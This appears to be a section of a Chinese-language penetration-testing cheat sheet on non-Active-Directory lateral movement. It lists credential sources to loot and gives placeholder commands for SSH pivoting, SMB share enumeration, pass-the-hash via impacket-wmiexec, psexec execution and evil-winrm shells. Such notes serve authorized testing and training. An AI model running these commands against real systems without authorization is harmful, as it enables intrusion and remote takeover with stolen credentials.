# 8. 非 AD 橫向移動

<a id="sec-8"></a>

- Linux：SSH 私鑰、bash history、Web/DB config、/etc/hosts、routing、process。
- Windows：local admin 密碼/hash、SMB/WMI/WinRM、shares、hostname。
- 需要轉發時看第 7 章。先處理路由，不急著建立複雜持久化。

## 8.1 Linux

```bash
# 先驗證身份與 host，再決定是否需要互動 shell
ssh <USER>@<TARGET>
ssh -i <KEY> <USER>@<TARGET>
# 已有 SSH pivot 時，直接指定下一跳
ssh -J <PIVOT_USER>@<PIVOT> <USER>@<TARGET>
```

新主機登入成功後重新做最小枚舉。SSH 能登入不代表是 root，也不代表能讀取所有檔案。

## 8.2 Windows standalone / workgroup

```bash
# 先確認 local account context 與 shares
nxc smb <TARGETS> -u <USER> -p '<PASS>' --local-auth --shares
# local Administrator 密碼：SMB service execution
impacket-psexec './Administrator:<PASS>@<TARGET>'
# local Administrator hash：WMI fallback
impacket-wmiexec './Administrator@<TARGET>' -hashes ':<NTLM>'
# WinRM 可用時取得互動 shell
evil-winrm -i <TARGET> -u <USER> -p '<PASS>'
```

SMB 認證成功不一定能建立 service。用 `--shares`、`C$`、WinRM、WMI 或 RDP 分開確認權限。`./USER` 或 `--local-auth` 用來區分 local account 和 domain credential。
